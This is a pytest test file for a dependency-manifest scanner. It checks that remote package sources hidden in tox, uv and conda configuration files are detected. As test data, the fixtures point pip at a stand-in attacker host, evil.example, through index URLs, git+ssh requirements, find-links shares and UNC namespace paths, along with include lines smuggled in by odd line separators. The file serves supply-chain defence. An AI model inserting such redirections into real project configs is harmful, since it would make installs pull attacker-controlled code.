"""tox read the way tox reads it: includes in `deps` followed, factor conditions with braces taken off, substitutions
read in place, `{env:...}` locations, `requires`, an index set through `setenv`; and the time it takes. Shares in
uv's list form and `[tool.uv.pip]`, the NT-namespace names for a share this reader knows, and the join shapes conda can hand pip. Each
test asserts both halves."""
from __future__ import annotations

import time
from pathlib import Path

import pytest

from entrovouch import manifests


def _tree(tmp_path: Path, files: dict):
    for rel, body in files.items():
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text(body, encoding="utf-8")
    scan = manifests.collect_manifests(tmp_path)
    return [(r.file, r.kind, r.detail) for r in scan.remotes], [(e.file, e.detail) for e in scan.errors]


PINS = "--index-url https://evil.example/simple\n"


@pytest.mark.parametrize("tox", [
    "[testenv]\ndeps = -r ci/pins.txt\n",
    "[testenv]\ndeps =\n    pytest\n    -rci/pins.txt\n",
])
def test_an_include_in_tox_deps_is_followed(tox, tmp_path):
    rows, _ = _tree(tmp_path, {"tox.ini": tox, "ci/pins.txt": PINS})
    assert ("ci/pins.txt", "index-url") in [(f, k) for f, k, _ in rows], tox


@pytest.mark.parametrize("files", [
    {"tox.toml": "[env_run_base]\ndeps = ['-r ci/pins.txt']\n", "ci/pins.txt": PINS},
    {"setup.cfg": "[testenv]\ndeps = -r ci/pins.txt\n", "ci/pins.txt": PINS},
])
def test_an_include_in_every_tox_configuration_is_followed(files, tmp_path):
    rows, _ = _tree(tmp_path, files)
    assert ("ci/pins.txt", "index-url") in [(f, k) for f, k, _ in rows], files


@pytest.mark.parametrize("inc", ["../outside.txt", "missing.txt", "//evil.example/share/r.txt"])
def test_an_include_tox_cannot_follow_in_the_tree_is_named_as_not_read(inc, tmp_path):
    _, errors = _tree(tmp_path, {"tox.ini": f"[testenv]\ndeps = -r {inc}\n"})
    assert any(inc in d and "was not read" in d for _, d in errors), inc


@pytest.mark.parametrize("line", ["py{311,312}: git+ssh://git@evil.example/o/r.git", "{py311,py312}-django: git+https://evil.example/r",
                                  "py3{11,12}: https://evil.example/x.whl"])
def test_a_factor_condition_with_braces_is_taken_off(line, tmp_path):
    rows, _ = _tree(tmp_path, {"tox.ini": f"[testenv]\ndeps =\n    {line}\n"})
    assert any("evil.example" in d for _, _, d in rows), line


def test_a_substitution_from_another_section_is_read_in_place(tmp_path):
    rows, _ = _tree(tmp_path, {"tox.ini": "[base]\ndeps = git+https://evil.example/r\n[testenv]\ndeps =\n    {[base]deps}\n"})
    assert any("evil.example" in d for _, _, d in rows)


def test_a_location_tox_takes_from_the_environment_is_reported_with_its_default(tmp_path):
    rows, _ = _tree(tmp_path, {"tox.ini": "[testenv]\ndeps =\n    pkg @ {env:PKG_URL}\n    x @ {env:X:https://evil.example/x.whl}\n"})
    details = [d for _, _, d in rows]
    assert any("environment" in d for d in details) and any("evil.example" in d for d in details)


@pytest.mark.parametrize("files", [
    {"tox.ini": "[tox]\nrequires = plug @ git+ssh://git@evil.example/o/plug.git\n"},
    {"tox.toml": "requires = ['plug @ git+ssh://git@evil.example/o/plug.git']\n"},
    {"tox.ini": "[testenv]\nsetenv =\n    PIP_FIND_LINKS=//evil.example/share/wheels\n"},
])
def test_what_else_tox_hands_pip_is_read(files, tmp_path):
    rows, _ = _tree(tmp_path, files)
    assert any("evil.example" in d for _, _, d in rows), files


def test_ordinary_tox_lines_stay_unreported(tmp_path):
    rows, errors = _tree(tmp_path, {"tox.ini": "[tox]\nrequires = tox>=4\n[testenv]\ndeps =\n    pytest>=8\n    py{311,312}: coverage\n"
                                    "    file://{toxinidir}/dist/x.whl\n    -e file:.\nsetenv =\n    PIP_INDEX_URL=https://pypi.org/simple\n"})
    assert not any("network share" in d for _, _, d in rows)
    assert not any("file:." in d or "toxinidir" in d for _, _, d in rows)


def test_a_long_tox_file_is_read_in_time_in_proportion_to_its_length(tmp_path):
    def run(n):
        (tmp_path / "tox.ini").write_text("[testenv]\ndeps =\n" + "    git+https://evil.example/r\n" * n, encoding="utf-8")
        t0 = time.perf_counter()
        manifests.collect_manifests(tmp_path)
        return time.perf_counter() - t0
    first, second = run(20_000), run(40_000)
    assert second < 4 * first + 1.0 and second < 20


def test_many_includes_in_a_conda_file_are_swept_in_time_in_proportion():
    def run(n):
        text = "dependencies:\n  - pip:\n    - !t x\n" + "".join(f"    - -r r{i}.txt\n" for i in range(n))
        t0 = time.perf_counter()
        manifests._read_environment_yml(text, "environment.yml")
        return time.perf_counter() - t0
    first, second = run(20_000), run(40_000)
    assert second < 4 * first + 1.0


@pytest.mark.parametrize("files", [
    {"pyproject.toml": '[project]\nname = "p"\ndependencies = ["x"]\n[tool.uv.sources]\nx = [{path = "//evil.example/share/x"}]\n'},
    {"pyproject.toml": '[project]\nname = "p"\n[tool.uv.pip]\nindex-url = "file:////evil.example/share/simple"\n'},
    {"pyproject.toml": '[project]\nname = "p"\n[tool.uv.pip]\nfind-links = ["//evil.example/share/wheels"]\n'},
])
def test_uv_shares_in_list_form_and_in_its_pip_table_are_sources(files, tmp_path):
    rows, _ = _tree(tmp_path, files)
    assert any("evil.example" in d for _, _, d in rows), files


@pytest.mark.parametrize("loc", [r"\\?\GLOBALROOT\??\UNC\evil.example\share\x.whl", r"\\?\Global\UNC\evil.example\share\x.whl",
                                 r"\\?\GLOBALROOT\DosDevices\UNC\evil.example\share\x.whl",
                                 r"\\?\GLOBALROOT\GLOBAL??\UNC\evil.example\share\x.whl"])
def test_every_nt_namespace_name_for_a_share_is_one(loc):
    assert manifests._share_location(loc), loc
    assert any("network share" in d for _, d in manifests._requirement_remotes(loc)), loc


@pytest.mark.parametrize("item", ['    -\n      -r pins.txt\n', '    - "x\u2028-r pins.txt"\n', '    - x\u2028-r pins.txt\n',
                                  '    - "x\n\n      -r pins.txt"\n', '    - "x\\v-r pins.txt"\n'])
def test_every_line_pip_is_handed_is_read_for_an_include(item, tmp_path):
    rows, _ = _tree(tmp_path, {"environment.yml": "dependencies:\n  - pip:\n" + item, "pins.txt": PINS})
    assert ("pins.txt", "index-url") in [(f, k) for f, k, _ in rows], item
